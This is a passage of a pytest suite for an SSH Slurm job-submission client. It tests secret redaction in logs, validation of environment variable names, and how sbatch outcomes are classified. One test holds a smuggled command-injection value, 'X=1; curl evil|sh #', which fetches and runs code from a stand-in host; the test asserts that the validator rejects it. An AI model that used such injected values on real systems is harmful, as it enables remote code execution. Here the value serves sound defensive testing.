        out = _redact_exports("export API_KEY='sk-secret' && sbatch job.sh")
        assert "sk-secret" not in out
        assert "export API_KEY='***'" in out

    def test_env_key_regex_rejects_shell_metachars(self):
        from srunx.ssh.core.slurm import _ENV_KEY_RE

        assert _ENV_KEY_RE.fullmatch("API_KEY")
        assert not _ENV_KEY_RE.fullmatch("X=1; curl evil|sh #")
        assert not _ENV_KEY_RE.fullmatch("1BAD")

    def test_get_slurm_env_setup_rejects_bad_key(self):
        client = SSHSlurmClient(hostname="h", username="u", key_filename="k")
        with pytest.raises(ValueError, match="Invalid environment variable name"):
            client.slurm._get_slurm_env_setup({"BAD KEY": "v"})

    def test_redaction_applies_before_outer_quote(self):
        """Regression: redact the unquoted command, not the shlex.quoted one.

        The debug log wraps the command in `bash -l -c <shlex.quote(cmd)>`.
        Quoting rewrites the inner `export KEY='...'` single quotes into
        `'"'"'` sequences the redaction regex can't match, so redaction must
        run on the unquoted string.
        """
        import shlex

        from srunx.ssh.core.slurm import _redact_exports

        client = SSHSlurmClient(hostname="h", username="u", key_filename="k")
        final_command = client.slurm._get_slurm_env_setup({"API_KEY": "sk-secret"})
        assert "sk-secret" in final_command  # unredacted baseline

        # The (fixed) log path: redact then quote — secret is gone.
        logged = f"bash -l -c {shlex.quote(_redact_exports(final_command))}"
        assert "sk-secret" not in logged
        # The (buggy) log path: quote then redact — secret would survive.
        buggy = _redact_exports(f"bash -l -c {shlex.quote(final_command)}")
        assert "sk-secret" in buggy


class TestRemoteSbatchOutcomeClassification:
    """One test per row of the plan's sbatch outcome classification table."""

    @staticmethod
    def _markers(cmd: str) -> tuple[str, str]:
        m = re.search(r"__SRUNX_SBATCH_BEGIN_([0-9a-f]+)__", cmd)
        assert m, f"command has no BEGIN marker: {cmd}"
        return (
            f"__SRUNX_SBATCH_BEGIN_{m.group(1)}__",
            f"__SRUNX_SBATCH_END_{m.group(1)}__",
        )

    @classmethod
    def _prep(cls, client, result=None, *, side_effect=None, noise=""):
        """Simulate the remote shell around the bracketed sbatch invocation.

        ``result`` is what sbatch itself produced: (stdout, stderr, exit);
        ``noise`` is profile output before BEGIN on both streams. A status of
        ``-1`` / ``None`` is passed through raw (lost channel).
        """
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        client.slurm._get_slurm_command = Mock(return_value="sbatch")
        client.slurm._secret_file_exists = Mock(return_value=False)
        if result is not None and result[2] in (-1, None):
            client.slurm.execute_slurm_command = Mock(return_value=result)
            return

        def fake(cmd, *a, **kw):
            if side_effect is not None:
                raise side_effect
            out, err, rc = result
            return _remote_shell(cmd, out, err, rc, noise_out=noise, noise_err=noise)

        client.slurm.execute_slurm_command = Mock(side_effect=fake)

    @classmethod
    def _prep_raw(cls, client, stdout_fn, status=0):
        cls._prep(client, ("", "", 0))
        client.slurm.execute_slurm_command = Mock(
            side_effect=lambda cmd, *a, **kw: (
                stdout_fn(*cls._markers(cmd)),
                "",
                status,
            )
        )

    def test_command_brackets_sbatch_between_markers(self, client):
        self._prep(client, ("Submitted batch job 1", "", 0))
        client.slurm.submit_remote_sbatch_file_checked("/r/x.sh", submit_cwd="/w d")
        cmd = client.slurm.execute_slurm_command.call_args[0][0]
        begin, end = self._markers(cmd)
        assert cmd.index("cd '/w d' && ") < cmd.index(begin)
        assert cmd.index(begin) < cmd.index("sbatch ") < cmd.index(end)

    @pytest.mark.parametrize(
        ("noise", "own", "expected"),
        [
            (
                "sbatch: error: Batch job submission failed: Socket timed out on "
                "send/recv operation\nSubmitted batch job 9",
                ("", "sbatch: error: Invalid partition name specified", 1),
                SbatchRejectedError,
            ),
            (
                "sbatch: error: Invalid partition name specified\n",
                (
                    "",
                    "sbatch: error: Batch job submission failed: Socket timed out "
                    "on send/recv operation",
                    1,
                ),
                SbatchIndeterminateError,
            ),
        ],
        ids=["noise-looks-unknown", "noise-looks-rejected"],
    )
    def test_login_noise_does_not_decide(self, client, noise, own, expected):
        self._prep(client, own, noise=noise)
        with pytest.raises(expected):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_missing_end_marker_is_indeterminate(self, client):
        self._prep_raw(client, lambda b, e: f"\n{b}\nsbatch: error: x\n")
        with pytest.raises(SbatchIndeterminateError, match="end marker"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_no_begin_marker_means_sbatch_never_ran(self, client):
        """The shell stopped before sbatch (``cd`` or the environment setup
        failed, so it exits non-zero): nothing was submitted."""
        self._prep_raw(client, lambda b, e: "bash: cd: /w: No such file\n", 1)
        with pytest.raises(SbatchRejectedError, match="did not run"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_no_marker_from_a_shell_that_finished_is_indeterminate(self, client):
        """Exit 0 without any marker: the wrapper ran to its end, but a login
        file discarded both streams (``exec >/dev/null 2>&1``)."""
        self._prep_raw(client, lambda b, e: "", 0)
        with pytest.raises(SbatchIndeterminateError, match="a job may exist"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_markers_must_be_whole_lines(self, client):
        """Output that only contains the marker text does not count."""
        self._prep_raw(
            client, lambda b, e: f"echo {b}\nSubmitted batch job 3\nx {e} 0\n", 1
        )
        with pytest.raises(SbatchRejectedError, match="did not run"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_job_id_outside_markers_is_ignored(self, client):
        self._prep(
            client, ("", "sbatch: error: bad", 1), noise="Submitted batch job 9\n"
        )
        with pytest.raises(SbatchRejectedError):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_rejected_when_remote_script_validation_fails(self, client):
        client.files.validate_remote_script = Mock(return_value=(False, "missing"))
        client.slurm.execute_slurm_command = Mock()

        with pytest.raises(SbatchRejectedError, match="missing"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")
        client.slurm.execute_slurm_command.assert_not_called()

    def test_rejected_when_dependency_format_is_bad(self, client):
        self._prep(client, ("", "", 0))

        with pytest.raises(SbatchRejectedError, match="dependency"):
            client.slurm.submit_remote_sbatch_file_checked(
                "/r/x.sh", dependency="bogus"
            )
        client.slurm.execute_slurm_command.assert_not_called()

    def test_rejected_when_exception_before_command_is_sent(self, client):
        client.files.validate_remote_script = Mock(side_effect=OSError("boom"))
        client.slurm.execute_slurm_command = Mock()

        with pytest.raises(SbatchRejectedError, match="boom"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")
        client.slurm.execute_slurm_command.assert_not_called()

    def test_rejected_on_nonzero_exit_without_job_id(self, client):
        self._prep(client, ("", "sbatch: error: invalid partition", 1))

        with pytest.raises(SbatchRejectedError, match="invalid partition"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    @pytest.mark.parametrize(
        "result",
        [
            ("", "", 1),
            ("", "bash: line 1: sbatch: command not found", 127),
            ("some stdout", "ssh: warning", 1),
        ],
        ids=["bare-exit-1", "not-found", "no-error-line"],
    )
    def test_exit_1_to_127_without_a_job_id_is_a_rejection(self, client, result):
        """Between the markers the exit code is sbatch's own, not a wrapper's
        (127: sbatch was not found), so nothing was submitted."""
        self._prep(client, result)

        with pytest.raises(SbatchRejectedError):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    @pytest.mark.parametrize("rc", [128, 137, 255])
    def test_exit_from_a_signal_is_indeterminate(self, client, rc):
        self._prep(client, ("", "sbatch: error: Invalid partition name", rc))

        with pytest.raises(SbatchIndeterminateError, match="signal"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_rejected_when_sbatch_error_text_is_in_stdout_stream(self, client):
        self._prep(client, ("sbatch: error: Batch job submission failed", "", 1))

        with pytest.raises(SbatchRejectedError, match="submission failed"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_indeterminate_on_exit_zero_without_job_id(self, client):
        self._prep(client, ("weird output", "", 0))

        with pytest.raises(SbatchIndeterminateError):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_job_id_with_nonzero_exit_returns_the_job(self, client):
        """The job exists; reporting it lets the caller monitor it."""
        self._prep(client, ("Submitted batch job 4242", "warn", 1))

        job = client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

        assert job.job_id == "4242"

    @pytest.mark.parametrize("status", [-1, None])
    def test_indeterminate_when_channel_reports_no_exit_status(self, client, status):
        # paramiko's recv_exit_status() returns -1 on a closed channel.
        self._prep(client, ("", "", status))

        with pytest.raises(SbatchIndeterminateError, match="no exit status"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_indeterminate_when_exception_after_command_is_sent(self, client):
        self._prep(client, side_effect=EOFError("channel closed"))

        with pytest.raises(SbatchIndeterminateError, match="channel closed"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_lost_channel_through_real_connection_is_indeterminate(self, client):
        """End to end through ``SSHConnection.execute_command``: a channel that
        closed without a status makes paramiko return -1."""
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        client.slurm._get_slurm_command = Mock(return_value="sbatch")
        client.slurm._secret_file_exists = Mock(return_value=False)
        stdout = Mock()
        stdout.read.return_value = b""
        stdout.channel.recv_exit_status.return_value = -1
        stderr = Mock()
        stderr.read.return_value = b""
        client.connection.ssh_client.exec_command = Mock(
            return_value=(Mock(), stdout, stderr)
        )

        with pytest.raises(SbatchIndeterminateError):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")

    def test_success_returns_job(self, client):
        self._prep(client, ("Submitted batch job 77", "", 0))

        job = client.slurm.submit_remote_sbatch_file_checked(
            "/r/x.sh", job_name="train"
        )

        assert job.job_id == "77"
        assert job.name == "train"
        assert job.script_path == "/r/x.sh"

    @pytest.mark.parametrize(
        "result",
        [
            ("", "Killed", 137),
            ("odd", "", 0),
            ("", "", -1),
            (
                "",
                "sbatch: error: Batch job submission failed: Socket timed out on "
                "send/recv operation",
                1,
            ),
        ],
    )
    def test_none_returning_wrapper_passes_indeterminate_outcomes(self, client, result):
        """``None`` means rejected; a job that may exist must not look rejected
        (the workflow runner retried on ``None`` and duplicated the job)."""
        self._prep(client, result)

        with pytest.raises(SbatchIndeterminateError):
            client.slurm.submit_remote_sbatch_file("/r/x.sh")

    def test_none_returning_wrapper_returns_job_on_success(self, client):
        self._prep(client, ("Submitted batch job 5", "", 0))

        job = client.slurm.submit_remote_sbatch_file("/r/x.sh")

        assert job is not None
        assert job.job_id == "5"

    def test_typed_errors_share_a_base_and_runtime_error(self):
        assert issubclass(SbatchRejectedError, SbatchSubmitError)
        assert issubclass(SbatchIndeterminateError, SbatchSubmitError)
        assert issubclass(SbatchSubmitError, RuntimeError)


class TestCommandTimeouts:
    """#282: sbatch may stay silent for minutes (a busy controller makes it
    retry), so it gets a larger limit than ordinary commands."""

    @staticmethod
    def _sbatch_ok(client):
        client.files.write_remote_file = Mock()
        client.files.upload_file = Mock(return_value="/tmp/srunx/job.sh")
        client.files.validate_remote_script = Mock(return_value=(True, ""))
        client.connection.execute_command = Mock(return_value=("", "", 0))
        client.slurm._get_slurm_command = Mock(return_value="sbatch")
        client.slurm._secret_file_exists = Mock(return_value=False)
        client.slurm.execute_slurm_command = _answers("Submitted batch job 5")

    def test_slurm_command_forwards_its_timeout(self, client):
        client.slurm._secret_file_exists = Mock(return_value=False)
        client.connection.execute_command = Mock(return_value=("", "", 0))

        client.slurm.execute_slurm_command("squeue -h")
        client.slurm.execute_slurm_command("sacct -j 1", timeout=123)

        timeouts = [
            c.kwargs["timeout"]
            for c in client.connection.execute_command.call_args_list
        ]
        assert timeouts == [None, 123]  # None: the cluster's command_timeout

    def test_uploaded_script_sbatch_gets_the_long_timeout(self, client):
        from srunx.ssh.core.connection import LONG_COMMAND_TIMEOUT

        self._sbatch_ok(client)

        assert client.slurm.submit_sbatch_job("#!/bin/bash\n", job_name="j")
        kwargs = client.slurm.execute_slurm_command.call_args.kwargs
        assert kwargs["timeout"] == LONG_COMMAND_TIMEOUT

    def test_sbatch_file_gets_the_long_timeout(self, client, tmp_path):
        from srunx.ssh.core.connection import LONG_COMMAND_TIMEOUT

        script = tmp_path / "job.sh"
        script.write_text("#!/bin/bash\n")
        self._sbatch_ok(client)

        assert client.slurm.submit_sbatch_file(str(script))
        kwargs = client.slurm.execute_slurm_command.call_args.kwargs
        assert kwargs["timeout"] == LONG_COMMAND_TIMEOUT

    def test_in_place_sbatch_gets_the_long_timeout(self, client):
        from srunx.ssh.core.connection import LONG_COMMAND_TIMEOUT

        TestRemoteSbatchOutcomeClassification._prep(
            client, ("Submitted batch job 1", "", 0)
        )

        client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")
        kwargs = client.slurm.execute_slurm_command.call_args.kwargs
        assert kwargs["timeout"] == LONG_COMMAND_TIMEOUT

    def test_a_larger_configured_timeout_wins(self, client):
        client.connection.command_timeout = 900
        TestRemoteSbatchOutcomeClassification._prep(
            client, ("Submitted batch job 1", "", 0)
        )

        client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")
        assert client.slurm.execute_slurm_command.call_args.kwargs["timeout"] == 900

    def test_timed_out_in_place_sbatch_is_indeterminate(self, client):
        TestRemoteSbatchOutcomeClassification._prep(
            client,
            ("", "", 0),
            side_effect=TransportTimeoutError("SSH command on h timed out"),
        )

        with pytest.raises(SbatchIndeterminateError, match="timed out"):
            client.slurm.submit_remote_sbatch_file_checked("/r/x.sh")


class TestSbatchOutcomeAfterSending:
    """A job may exist once sbatch was sent: a lost answer is not a rejection.

    Returning ``None`` (= rejected) there made the workflow runner resubmit a
    job that might already be queued (#282 review).
    """

    _sbatch_ok = staticmethod(TestCommandTimeouts._sbatch_ok)

    @pytest.mark.parametrize(
        "failure",
        [
            TransportTimeoutError("SSH command on h timed out after 300 s"),
            OSError("Socket is closed"),
        ],
        ids=["timeout", "connection-lost"],
    )
    def test_uploaded_script_sbatch_without_an_answer_is_indeterminate(
        self, client, failure
    ):
        self._sbatch_ok(client)
        client.slurm.execute_slurm_command = Mock(side_effect=failure)

        with pytest.raises(SbatchIndeterminateError, match="outcome unknown"):
            client.slurm.submit_sbatch_job("#!/bin/bash\n", job_name="j")

    def test_uploaded_script_sbatch_without_exit_status_is_indeterminate(self, client):
        self._sbatch_ok(client)
        client.slurm.execute_slurm_command = Mock(return_value=("", "", -1))

        with pytest.raises(SbatchIndeterminateError, match="no exit status"):
            client.slurm.submit_sbatch_job("#!/bin/bash\n", job_name="j")

    def test_uploaded_script_rejection_stays_a_rejection(self, client):
        self._sbatch_ok(client)
        client.slurm.execute_slurm_command = _answers(
            err="sbatch: error: invalid partition", rc=1
        )

        assert client.slurm.submit_sbatch_job("#!/bin/bash\n", job_name="j") is None

    def test_failure_before_sending_is_a_rejection(self, client):
        self._sbatch_ok(client)
        client.files.write_remote_file = Mock(
            side_effect=TransportTimeoutError("SSH file transfer on h timed out")
        )

        assert client.slurm.submit_sbatch_job("#!/bin/bash\n", job_name="j") is None
        client.slurm.execute_slurm_command.assert_not_called()

    @pytest.mark.parametrize("local", [True, False], ids=["uploaded", "remote"])
    def test_sbatch_file_without_an_answer_is_indeterminate(
        self, client, tmp_path, local
    ):
        script = tmp_path / "job.sh"
        if local:
            script.write_text("#!/bin/bash\n")
        self._sbatch_ok(client)
        client.slurm.execute_slurm_command = Mock(
            side_effect=TransportTimeoutError("SSH command on h timed out")
        )

        with pytest.raises(SbatchIndeterminateError, match="outcome unknown"):
            client.slurm.submit_sbatch_file(str(script))

    def test_in_place_wrapper_passes_indeterminate_through(self, client):
        TestRemoteSbatchOutcomeClassification._prep(
            client,
            ("", "", 0),
            side_effect=TransportTimeoutError("SSH command on h timed out"),
        )

        with pytest.raises(SbatchIndeterminateError):
            client.slurm.submit_remote_sbatch_file("/r/x.sh")

    def test_in_place_wrapper_still_returns_none_on_rejection(self, client):
        TestRemoteSbatchOutcomeClassification._prep(
            client, ("", "sbatch: error: invalid partition", 1)
        )

        assert client.slurm.submit_remote_sbatch_file("/r/x.sh") is None


_SBATCH_PATHS = ["uploaded", "file-uploaded", "file-remote", "in-place"]

_TIMED_OUT = (
    "sbatch: error: Batch job submission failed: Socket timed out on send/recv "
    "operation"
)
_RETRYING = (
    "sbatch: error: Slurm temporarily unable to accept job, sleeping and retrying."
)
_INVALID_PARTITION = (
    "sbatch: error: Batch job submission failed: Invalid partition name specified"
)
_COMMUNICATION_FAILURES = [
    _TIMED_OUT,
    "sbatch: error: Batch job submission failed: Zero Bytes were transmitted or "
    "received",
    "sbatch: error: Batch job submission failed: Unable to contact slurm "
    "controller (send failure)",
    "sbatch: error: Batch job submission failed: Unable to contact slurm "
    "controller (receive failure)",
    "sbatch: error: Batch job submission failed: Unable to contact slurm "
    "controller (shutdown failure)",
    "sbatch: error: Batch job submission failed: Message send failure",
    "sbatch: error: Batch job submission failed: Message receive failure",
    "sbatch: error: Batch job submission failed: Communication shutdown failure",
    # errors in slurmctld's reply: the request itself arrived
    "sbatch: error: Batch job submission failed: Protocol authentication error",
    "sbatch: error: Batch job submission failed: Unexpected message received",
    "sbatch: error: Batch job submission failed: Insane message length",
]


class TestSbatchAnswerRule:
    """One rule for what sbatch answered, on every SSH sbatch path.

    Only sbatch's own output and exit code (between the markers) count. A
    whole ``Submitted batch job <id>`` stdout line means the job exists. A
    rejection (``None`` here: nothing was submitted, a caller may retry)
    needs exit 1-127, no job id, and a last ``sbatch: error:`` line that is
    not a communication failure after the request may have reached
    slurmctld. Everything else may hide a queued job: indeterminate.
    """

    @staticmethod
    def _submit(client, tmp_path, path, fake):
        if path == "in-place":
            TestRemoteSbatchOutcomeClassification._prep(client, ("", "", 0))
            client.slurm.execute_slurm_command = fake
            return client.slurm.submit_remote_sbatch_file("/r/x.sh")
        TestCommandTimeouts._sbatch_ok(client)
        client.slurm.execute_slurm_command = fake
        if path == "uploaded":
            return client.slurm.submit_sbatch_job("#!/bin/bash\n", job_name="j")
        script = tmp_path / "job.sh"
        if path == "file-uploaded":
            script.write_text("#!/bin/bash\n")
        return client.slurm.submit_sbatch_file(str(script))

    @pytest.mark.parametrize("path", _SBATCH_PATHS)
    @pytest.mark.parametrize(
        ("out", "rc"),
        [
            ("Submitted batch job 123", 0),
            ("Submitted batch job 123\r", 0),
            ("Submitted batch job 123 on cluster east", 0),
            ("Submitted batch job 123", 137),
            ("Submitted batch job 123", 1),
        ],
        ids=["ok", "crlf", "federation", "killed-after-accept", "exit-1"],
    )
    def test_a_whole_job_id_line_means_the_job_exists(
        self, client, tmp_path, path, out, rc
    ):
        client.slurm.logger = Mock()

        job = self._submit(client, tmp_path, path, _answers(out, rc=rc))

        assert job is not None
        assert job.job_id == "123"
        if rc:
            warning = str(client.slurm.logger.warning.call_args)
            assert str(rc) in warning and "123" in warning

    @pytest.mark.parametrize("path", _SBATCH_PATHS)
    @pytest.mark.parametrize(
        "fake",
        [
            # paramiko: the channel closed without an exit status
            lambda cmd, *a, **kw: (
                _remote_shell(cmd, "Submitted batch job 123")[0],
                "",
                -1,
            ),
            # the END marker never arrived
            lambda cmd, *a, **kw: (
                _remote_shell(cmd, "Submitted batch job 123")[0].split(
                    "__SRUNX_SBATCH_END"
                )[0],
                "",
                0,
            ),
        ],
        ids=["no-exit-status", "no-end-marker"],
    )
    def test_a_job_id_wins_over_a_lost_exit_status(self, client, tmp_path, path, fake):
        job = self._submit(client, tmp_path, path, Mock(side_effect=fake))

        assert job is not None
        assert job.job_id == "123"

    @pytest.mark.parametrize("path", _SBATCH_PATHS)
    @pytest.mark.parametrize(
        ("out", "err", "rc"),
        [
            ("", "Killed", 137),
            ("", _RETRYING, 137),
            ("", "", 0),
            ("unexpected output", "", 0),
            ("", _INVALID_PARTITION, 0),
            ("Submitted batch job 42 (not really)", "", 0),
            ("", f"{_INVALID_PARTITION}\n{_TIMED_OUT}", 1),
            ("", f"{_RETRYING}\n{_TIMED_OUT}", 1),
        ]
        + [("", line, 1) for line in _COMMUNICATION_FAILURES],
        ids=[
            "killed",
            "killed-while-retrying",
            "empty-exit-0",
            "unparsable-exit-0",
            "error-line-exit-0",
            "id-not-a-whole-line",
            "last-error-timed-out",
            "retrying-then-timed-out",
        ]
        + [f"communication-{i}" for i in range(len(_COMMUNICATION_FAILURES))],
    )
    def test_a_job_may_exist(self, client, tmp_path, path, out, err, rc):
        with pytest.raises(SbatchIndeterminateError, match="a job may exist"):
            self._submit(client, tmp_path, path, _answers(out, err, rc))

    @pytest.mark.parametrize("path", _SBATCH_PATHS)
    @pytest.mark.parametrize(
        ("out", "err", "rc"),
        [
            ("", _INVALID_PARTITION, 1),
            ("", f"{_TIMED_OUT}\n{_INVALID_PARTITION}", 1),
            (
                "",
                "sbatch: error: Batch job submission failed: Unable to contact "
                "slurm controller (connect failure)",
                1,
            ),
            (
                "",
                "sbatch: error: Batch job submission failed: Communication "
                "connection failure",
                1,
            ),
            # a partition named like the success line is still a rejection
            (
                "",
                "sbatch: error: invalid partition specified: Submitted batch job 42",
                1,
            ),
            ("", "Submitted batch job 42", 1),  # stderr, not stdout
            ("", "", 1),
            ("", "bash: line 1: sbatch: command not found", 127),
        ],
        ids=[
            "invalid-partition",
            "timed-out-then-rejected",
            "connect-failure",
            "connection-failure",
            "id-inside-error-text",
            "id-on-stderr",
            "bare-exit-1",
            "not-found",
        ],
    )
    def test_nothing_was_submitted(self, client, tmp_path, path, out, err, rc):
        assert self._submit(client, tmp_path, path, _answers(out, err, rc)) is None

    @pytest.mark.parametrize("path", _SBATCH_PATHS)
    @pytest.mark.parametrize(
        ("err", "expected"),
        [
            ("Submitted batch job 123", "123"),  # stdout redirected to stderr
            ("", SbatchIndeterminateError),
            (_INVALID_PARTITION, SbatchIndeterminateError),  # exit code was lost too
        ],
        ids=["id-on-stderr", "nothing", "error-line"],
    )
    def test_lost_stdout_is_not_sbatch_never_ran(
        self, client, tmp_path, path, err, expected
    ):
        """A login file discarded stdout (``exec >/dev/null``) but stderr
        shows sbatch started: only a job id sbatch printed decides."""

        def fake(cmd, *a, **kw):
            return ("", remote_sbatch_output(cmd, err=err, rc=1)[1], 0)

        if expected is SbatchIndeterminateError:
            with pytest.raises(SbatchIndeterminateError, match="a job may exist"):
                self._submit(client, tmp_path, path, Mock(side_effect=fake))
        else:
            job = self._submit(client, tmp_path, path, Mock(side_effect=fake))
            assert job is not None and job.job_id == expected

    @pytest.mark.parametrize("path", _SBATCH_PATHS)
    def test_sbatch_that_never_ran_is_nothing_submitted(self, client, tmp_path, path):
        """No BEGIN marker in a shell that finished: the environment setup
        failed before sbatch, so a caller may retry."""
        fake = Mock(return_value=("", "bash: module: command not found\n", 1))

        assert self._submit(client, tmp_path, path, fake) is None


class TestSbatchInARealShell:
    """The bracketed command run by a real ``bash`` with a fake ``sbatch``.

    Stands in for the remote shell: ``execute_slurm_command`` runs
    ``<setup> && <command>`` the way the real one prefixes its environment
    setup, with only the fake ``sbatch`` on ``PATH``.
    """

    @pytest.fixture
    def shell(self, client, tmp_path, real_subprocess):
        import shutil
        import subprocess

        bash = shutil.which("bash")
        assert bash is not None
        bin_dir = tmp_path / "bin"
        bin_dir.mkdir()
        ran = tmp_path / "sbatch-ran"
        state: dict[str, str] = {"setup": "true"}

        def install(body: str | None, setup: str = "true") -> None:
            state["setup"] = setup
            if body is not None:
                fake = bin_dir / "sbatch"
                fake.write_text(f"#!/bin/sh\n: > {ran}\n{body}\n")  # no touch on PATH
                fake.chmod(0o755)

        def run(cmd, *a, **kw):
            proc = subprocess.run(
                [bash, "--noprofile", "--norc", "-c", f"{state['setup']} && {cmd}"],
                capture_output=True,
                text=True,
                env={"PATH": str(bin_dir), "HOME": str(tmp_path)},
                cwd=tmp_path,
                timeout=30,
            )
            return proc.stdout, proc.stderr, proc.returncode

        TestCommandTimeouts._sbatch_ok(client)
        client.slurm.execute_slurm_command = Mock(side_effect=run)
        install.ran = ran  # type: ignore[attr-defined]
        return install

    @staticmethod
    def _submit(client, tmp_path, path, **kw):
        if path == "in-place":
            return client.slurm.submit_remote_sbatch_file("/r/x.sh", **kw)
        if path == "uploaded":
            return client.slurm.submit_sbatch_job("#!/bin/bash\n", job_name="j")
        script = tmp_path / "job.sh"
        if path == "file-uploaded":
            script.write_text("#!/bin/bash\n")
        return client.slurm.submit_sbatch_file(str(script))

    @pytest.mark.parametrize("path", _SBATCH_PATHS)
    @pytest.mark.parametrize(
        ("body", "expected"),
        [
            ("echo 'Submitted batch job 77'", "77"),
            ("echo 'Submitted batch job 77'; kill -KILL $$", "77"),
            (f"echo '{_RETRYING}' >&2; kill -KILL $$", SbatchIndeterminateError),
            (f"echo '{_TIMED_OUT}' >&2; exit 1", SbatchIndeterminateError),
            (f"echo '{_INVALID_PARTITION}' >&2; exit 1", None),
            (
                "echo 'sbatch: error: invalid partition specified: "
                "Submitted batch job 42' >&2; exit 1",
                None,
            ),
            (None, None),  # no sbatch on PATH: exit 127, nothing submitted
        ],
        ids=[
            "ok",
            "killed-after-accept",
            "killed-while-retrying",
            "timed-out",
            "rejected",
            "id-inside-error-text",
            "not-found",
        ],
    )
    def test_answer(self, client, tmp_path, shell, path, body, expected):
        shell(body)

        if expected is SbatchIndeterminateError:
            with pytest.raises(SbatchIndeterminateError, match="a job may exist"):
                self._submit(client, tmp_path, path)
            return
        job = self._submit(client, tmp_path, path)
        if expected is None:
            assert job is None
        else:
            assert job is not None and job.job_id == expected

    @pytest.mark.parametrize("path", _SBATCH_PATHS)
    def test_failed_setup_never_runs_sbatch(self, client, tmp_path, shell, path):
        shell("echo 'Submitted batch job 77'", setup="echo setup failed >&2; false")

        assert self._submit(client, tmp_path, path) is None
        assert not shell.ran.exists()

    @pytest.mark.parametrize("path", _SBATCH_PATHS)
    @pytest.mark.parametrize(
        ("setup", "body", "expected"),
        [
            # stdout discarded: sbatch ran and queued the job, its id is gone
            (
                "exec >/dev/null",
                "echo 'Submitted batch job 77'",
                SbatchIndeterminateError,
            ),
            (
                "exec >/dev/null",
                f"echo '{_INVALID_PARTITION}' >&2; exit 1",
                SbatchIndeterminateError,
            ),
            # both streams discarded: no marker at all, but the shell finished
            (
                "exec >/dev/null 2>&1",
                "echo 'Submitted batch job 77'",
                SbatchIndeterminateError,
            ),
            # stdout sent to stderr: sbatch's own id line still counts
            ("exec 1>&2", "echo 'Submitted batch job 77'", "77"),
        ],
        ids=[
            "stdout-discarded",
            "stdout-discarded-rejected",
            "both-discarded",
            "stdout-to-stderr",
        ],
    )
    def test_login_file_redirecting_output(
        self, client, tmp_path, shell, path, setup, body, expected
    ):
        shell(body, setup=setup)

        if expected is SbatchIndeterminateError:
            with pytest.raises(SbatchIndeterminateError, match="a job may exist"):
                self._submit(client, tmp_path, path)
        else:
            job = self._submit(client, tmp_path, path)
            assert job is not None and job.job_id == expected
        assert shell.ran.exists()

    def test_failed_cd_never_runs_sbatch(self, client, tmp_path, shell):
        shell("echo 'Submitted batch job 77'")

        job = client.slurm.submit_remote_sbatch_file(
            "/r/x.sh", submit_cwd=str(tmp_path / "missing")
        )

        assert job is None
        assert not shell.ran.exists()

    @pytest.mark.parametrize("path", _SBATCH_PATHS)
    def test_login_output_does_not_decide(self, client, tmp_path, shell, path):
        """Profile output before sbatch, without a trailing newline and with
        lines that look like an answer, is not sbatch's."""
        shell(
            f"echo '{_INVALID_PARTITION}' >&2; exit 1",
            setup=(
                f"printf 'Submitted batch job 5'; printf '%s' '{_TIMED_OUT}' >&2; true"
            ),
        )

        assert self._submit(client, tmp_path, path) is None
